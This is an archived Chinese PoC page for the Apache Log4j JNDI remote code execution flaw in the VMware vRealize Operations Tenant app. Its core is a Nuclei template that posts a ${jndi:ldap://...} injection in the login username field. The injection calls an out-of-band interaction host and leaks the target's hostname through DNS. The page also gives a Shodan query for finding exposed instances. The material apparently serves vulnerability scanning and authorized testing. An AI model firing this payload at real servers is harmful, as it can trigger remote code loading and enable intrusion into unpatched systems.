---
title: 'vrealize-operations-log4j-rce: VMware vRealize Operations Tenant - JNDI Remote Code Execution (Apache Log4j)'
cve: ''
severity: 高危
type: ''
vendor: vmware
product: VMware vRealize Operations
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/vmware/vrealize-operations-log4j-rce.yaml
biupoc_url: https://poc.biu.life/ti/QtYQBa6nnkYoGaUDv0UNVQzLk3T5vLKZCP4UnvM0RQngEYgi0Xg4ad6kmSAB5zqV79bkd6W_1DxlhqP8d7TaGUP3_AL3iVVvj04nzx7Ddjmx0s3VTvCEeZNYpKHJScu9UxetkhjvvrhizwOEttFyLJG8XyhS
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/vmware/vrealize-operations-log4j-rce.yaml
- https://pentest-tools.com/vulnerabilities-exploits/vmware-vrealize-operations-tenant-jndi-remote-code-execution-apache-log4j_22833
- https://knowledge.broadcom.com/external/article?legacyId=87076
- https://www.tenable.com/plugins/nessus/156932
- https://s4e.io/tools/vmware-vrealize-operations-tenant-remote-code-execution
- https://www.vmware.com/security/advisories/VMSA-2021-0028.html
- https://techietech.org/patching-vmware-vrealize-operations-for-log4j-vulnerability-cve-2021-44228-cve-2021-45046/
---

# vrealize-operations-log4j-rce: VMware vRealize Operations Tenant - JNDI Remote Code Execution (Apache Log4j)

> 数据来源：[BiuPoC](https://poc.biu.life/ti/QtYQBa6nnkYoGaUDv0UNVQzLk3T5vLKZCP4UnvM0RQngEYgi0Xg4ad6kmSAB5zqV79bkd6W_1DxlhqP8d7TaGUP3_AL3iVVvj04nzx7Ddjmx0s3VTvCEeZNYpKHJScu9UxetkhjvvrhizwOEttFyLJG8XyhS) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：VMware vRealize Operations
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

VMware vRealize Operations is susceptible to a critical vulnerability in Apache Log4j which may allow remote code execution in an impacted vRealize Operations Tenant application.

## PoC

```yaml
id: vrealize-operations-log4j-rce

info:
  name: VMware vRealize Operations Tenant - JNDI Remote Code Execution (Apache Log4j)
  author: bughuntersurya
  severity: critical
  description: |
    VMware vRealize Operations is susceptible to a critical vulnerability in Apache Log4j which may allow remote code execution in an impacted vRealize Operations Tenant application.
  reference:
    - https://www.vmware.com/security/advisories/VMSA-2021-0028.html
    - https://core.vmware.com/vmsa-2021-0028-questions-answers-faq
    - https://nvd.nist.gov/vuln/detail/CVE-2021-44228
    - https://nvd.nist.gov/vuln/detail/CVE-2021-45046
    - https://logging.apache.org/log4j/2.x/security.html
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cve-id: CVE-2021-44228
    cwe-id: CWE-77
    cpe: cpe:2.3:a:vmware:vrealize_operations:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    shodan-query: http.title:"vRealize Operations Tenant App"
    product: vrealize_operations
    vendor: vmware
  tags: cve,cve2021,oast,rce,log4j,vmware,vrealize,kev,vuln
variables:
  rand1: '{{rand_int(111, 999)}}'
  rand2: '{{rand_int(111, 999)}}'

http:
  - raw:
      - |
        POST /suite-api/api/auth/token/acquire HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json
        Origin: {{RootURL}}
        Referer: {{RootURL}}/ui/

        {"username":"${jndi:ldap://${:-{{rand1}}}${:-{{rand2}}}.${hostName}.username.{{interactsh-url}}}","password":"admin"}

    matchers-condition: and
    matchers:
      - type: word
        part: interactsh_protocol # Confirms the DNS Interaction
        words:
          - "dns"

      - type: regex
        part: interactsh_request
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+'

    extractors:
      - type: kval
        kval:
          - interactsh_ip

      - type: regex
        part: interactsh_request
        group: 2
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+'

      - type: regex
        part: interactsh_request
        group: 1
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+'
# digest: 490a0046304402204472d9b281ed5ab7fe2be97e77d504650976604f810f8de37d5703d54d0dc4bb02202cd4cfd9105255b50ba180f522f6a585c335a7648b1f9ec2725b82b9eb0b4d2a:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_vrealize-operations-log4j-rce-vmware-vrealize-operations-tenant-jndi-remote-code-execution.yaml`](../../pocs/2025/2025_vrealize-operations-log4j-rce-vmware-vrealize-operations-tenant-jndi-remote-code-execution.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/vmware/vrealize-operations-log4j-rce.yaml
- https://pentest-tools.com/vulnerabilities-exploits/vmware-vrealize-operations-tenant-jndi-remote-code-execution-apache-log4j_22833
- https://knowledge.broadcom.com/external/article?legacyId=87076
- https://www.tenable.com/plugins/nessus/156932
- https://s4e.io/tools/vmware-vrealize-operations-tenant-remote-code-execution
- https://www.vmware.com/security/advisories/VMSA-2021-0028.html
- https://techietech.org/patching-vmware-vrealize-operations-for-log4j-vulnerability-cve-2021-44228-cve-2021-45046/
